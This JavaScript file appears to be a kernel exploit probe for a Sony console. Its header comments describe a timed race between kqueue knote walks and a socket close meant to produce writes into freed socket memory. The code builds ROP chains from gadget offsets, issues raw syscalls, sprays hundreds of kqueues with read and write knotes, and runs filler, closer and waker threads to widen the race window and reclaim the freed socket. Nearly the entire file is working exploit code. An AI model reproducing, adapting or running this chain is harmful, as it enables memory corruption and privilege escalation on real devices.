// probe126 — callout on CPU 0 captures U; the waker on T's rcv knlist wakes a
// closer on a user CPU; a second rcv+snd walk pair gives a later 2nd write.
//
// U is an *unconnected* socket(1,1,0): close(U) skips sodisconnect, shaving
// the free path.  T is a socketpair end with 460 kqueues, each carrying BOTH
// an EVFILT_READ knote and an EVFILT_WRITE knote with ident = T:
//   - block 1 (0x80738aea) walks T's rcv knlist, then writes U+0x76 (0x80738b16)
//   - block 2 (0x80738b59) re-captures T+0x448, walks T's snd knlist
//     (0x80738b8d), then writes U+0x76 again (0x80738bb9)
// The Sony peer-down bit (byte [so+0x12] |= 4 == so_state 0x40000) makes
// filt_soread (0x80716747) and filt_sowrite (0x8071692f) return 1, so both walks
// take the slow enqueue path.  The 2nd write is ~2x walk time after the first,
// widening the window in which the closer's close+reclaim must land.
//
// Waker knote is attached last on T's rcv list (SLIST head).  NOTE_LOWAT +
// SO_RCVLOWAT high keep it inactive at attach; cmd24 (delay>=0) clears +0x12
// and only the callback sets it again.
const P126_FILL = 360;
const P126_DELAY_US = 30000;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const mb = (n) => malloc(n);
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };
  const ts = (ms) => {
    const p = m(16);
    write64(p, 0);
    write64(p + 8, ms * 1000000);
    return p;
  };

  const tv = m(16);            // pair: tv[0]=T_peer, tv[1]=T (owner)
  const linkbuf = m(16);       // {fd0=U, fd1=T, delay_us}
  write32(linkbuf + 8, P126_DELAY_US);
  const ch = m(0x20);          // EVFILT_READ change
  write16(ch + 8, -1);
  write16(ch + 10, 1);
  write32(ch + 12, 1);         // NOTE_LOWAT
  write64(ch + 16, 0x100000);
  const chW = m(0x20);         // EVFILT_WRITE change
  write16(chW + 8, -2);
  write16(chW + 10, 1);
  write32(chW + 12, 1);
  write64(chW + 16, 0x100000);
  const scratch = m(8);
  const kqW = m(8);
  const kq2 = m(8);
  const rSlot = m(8);
  const evbuf = m(0x40);
  const evbuf2 = m(0x40);
  const val = m(4);
  const len = m(4);
  write32(len, 4);
  const high = m(4);
  write32(high, 0x100000);
  const kret = m(8);
  const kret2 = m(8);
  const tTail = m(16);
  const tArm = m(16);
  const tAttach = m(16);
  const tWake = m(16);
  const tSock = m(16);
  const ts30 = ts(30);
  const ts60 = ts(60);
  const ts90 = ts(90);
  const ts5 = ts(5);
  const rl = m(16);
  write64(rl, 4096);
  write64(rl + 8, 4096);

  // ---------- filler: one kqueue per knote, READ+WRITE on ident T ----------
  const st0 = mb(0x800 + P126_FILL * 16 * 8 + 0x100);
  const H0 = st0 + 0x800;
  const w0 = [];
  w0.push(t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, ch, STORE_EDI);
  w0.push(t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, chW, STORE_EDI);
  w0.push(t.pop_rdx, 1, t.pop_r8, 0, t.pop_r9, 0);
  for (let i = 0; i < P126_FILL; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rsi, ch, t.pop_rcx, 0, KEVENT,
      t.pop_rsi, chW, t.pop_rcx, 0, KEVENT,
    );
  }
  w0.push(t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);

  // ---------- closer ----------
  const stC = mb(0x2000);
  const HC = stC + 0x1000;
  const wC = [];
  wC.push(
    t.pop_rax, 363,
    t.pop_rdi, kqW, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0,
    t.pop_rcx, evbuf, t.pop_r8, 1, t.pop_r9, ts60,
    WRAP,
    t.pop_rdi, kret, t.store_rax,
  );
  wC.push(
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tWake,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  // close(U)  (U fd stored in uFdSlot by the main chain)
  wC.push(
    t.pop_rax, 6, t.pop_rdi, 0, MOV_EDI,   // patched below
  );
  // (placeholder replaced after we know uFdSlot)
  wC.length = 0; // rebuild in order with the real slot

  // ---------- main ----------
  const calls = [];
  const raw = (w, tag) => calls.push({ raw: w, tag });
  const sleep = (p, tag) => raw([
    t.pop_rax, 240, t.pop_rdi, p,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  ], tag);
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  raw([t.pop_rax, 195, t.pop_rdi, 8, t.pop_rsi, rl,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP], 'rlimit');

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, tv], tag: 'spT' });

  const uFdSlot = nextSlot();
  calls.push({ rax: 97, address: WRAP, args: [1, 1, 0, 0, 0, 0], tag: 'sockU' });

  // SO_RCVLOWAT high on T (belt and suspenders for the waker knote).
  raw([t.pop_rax, 105, t.pop_rdi, tv + 4, MOV_EDI,
    t.pop_rsi, 0xffff, t.pop_rdx, 0x1004, t.pop_rcx, high, t.pop_r8, 4,
    t.pop_r9, 0, WRAP], 'lowat');

  raw([KQUEUE, t.pop_rdi, kqW, t.store_rax], 'kqw');
  raw([KQUEUE, t.pop_rdi, kq2, t.store_rax], 'kq2');
  // tail waker FIRST on T's rcv list (oldest -> walked last)
  raw([t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, ch, STORE_EDI], 'wid2');
  raw([t.pop_rdi, kq2, MOV_EDI, t.pop_rsi, ch,
    t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, KEVENT], 'tail_add');

  // now build the closer with the real uFdSlot
  wC.push(
    t.pop_rax, 363,
    t.pop_rdi, kqW, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0,
    t.pop_rcx, evbuf, t.pop_r8, 1, t.pop_r9, ts60,
    WRAP,
    t.pop_rdi, kret, t.store_rax,
  );
  wC.push(
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tWake,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  wC.push(
    t.pop_rax, 6, t.pop_rdi, uFdSlot, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  wC.push(
    t.pop_rax, 97,
    t.pop_rdi, 1, t.pop_rsi, 1, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
    WRAP,
    t.pop_rdi, rSlot, t.store_rax,
  );
  wC.push(
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tSock,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  wC.push(
    t.pop_rax, 240, t.pop_rdi, ts5,
    t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
  );
  wC.push(
    t.pop_rax, 118, t.pop_rdi, rSlot, MOV_EDI,
    t.pop_rsi, 0xffff, t.pop_rdx, 0x1007,
    t.pop_rcx, val, t.pop_r8, len, t.pop_r9, 0, WRAP,
  );
  wC.push(t.pop_rdi, 0, THR_EXIT);
  emit(HC, wC);

  // ---------- tail-waker thread: timestamp the end of the rcv walk ----------
  const st2 = mb(0x400);
  const H2 = st2 + 0x200;
  emit(H2, [
    t.pop_rax, 363,
    t.pop_rdi, kq2, MOV_EDI,
    t.pop_rsi, 0, t.pop_rdx, 0,
    t.pop_rcx, evbuf2, t.pop_r8, 1, t.pop_r9, ts60,
    WRAP,
    t.pop_rdi, kret2, t.store_rax,
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, tTail,
    t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP,
    t.pop_rdi, 0, THR_EXIT,
  ]);

  calls.push({ address: THR, args: [mkThread(st0, 0x800), 0x68], tag: 'thr_fill' });
  sleep(ts30, 'fill');

  // linkbuf = {U, T, delay}; links and arms the callout.
  raw([t.pop_rdi, uFdSlot, MOV_EDI, t.pop_rsi, linkbuf, STORE_EDI], 'lbU');
  raw([t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, linkbuf + 4, STORE_EDI], 'lbT');
  raw([t.pop_rax, 99, t.pop_rdi, -1, t.pop_rsi, 0x20000024, t.pop_rdx, linkbuf,
    t.pop_rcx, 12, t.pop_r8, 0, t.pop_r9, 0, WRAP], 'linkarm');
  calls.push({ rax: 232, address: WRAP, args: [4, tArm, 0, 0, 0, 0], tag: 'tarm' });

  // waker knote LAST on T's rcv list -> SLIST head.
  raw([t.pop_rdi, tv + 4, MOV_EDI, t.pop_rsi, ch, STORE_EDI], 'wid');
  raw([t.pop_rdi, kqW, MOV_EDI, t.pop_rsi, ch,
    t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, KEVENT], 'wake_add');
  calls.push({ rax: 232, address: WRAP, args: [4, tAttach, 0, 0, 0, 0], tag: 'tattach' });

  calls.push({ address: THR, args: [mkThread(stC, 0x1000), 0x68], tag: 'thr_close' });
  calls.push({ address: THR, args: [mkThread(st2, 0x200), 0x68], tag: 'thr_tail' });
  sleep(ts90, 'tail');

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'val', addr: val, length: 4 },
    { tag: 'kret', addr: kret, length: 8 },
    { tag: 'arm', addr: tArm, length: 16 },
    { tag: 'attach', addr: tAttach, length: 16 },
    { tag: 'wake', addr: tWake, length: 16 },
    { tag: 'sock', addr: tSock, length: 16 },
    { tag: 'tailw', addr: tTail, length: 16 },
    { tag: 'kret2', addr: kret2, length: 8 },
    { tag: 'tv', addr: tv, length: 8 },
  ];
  return calls;
}
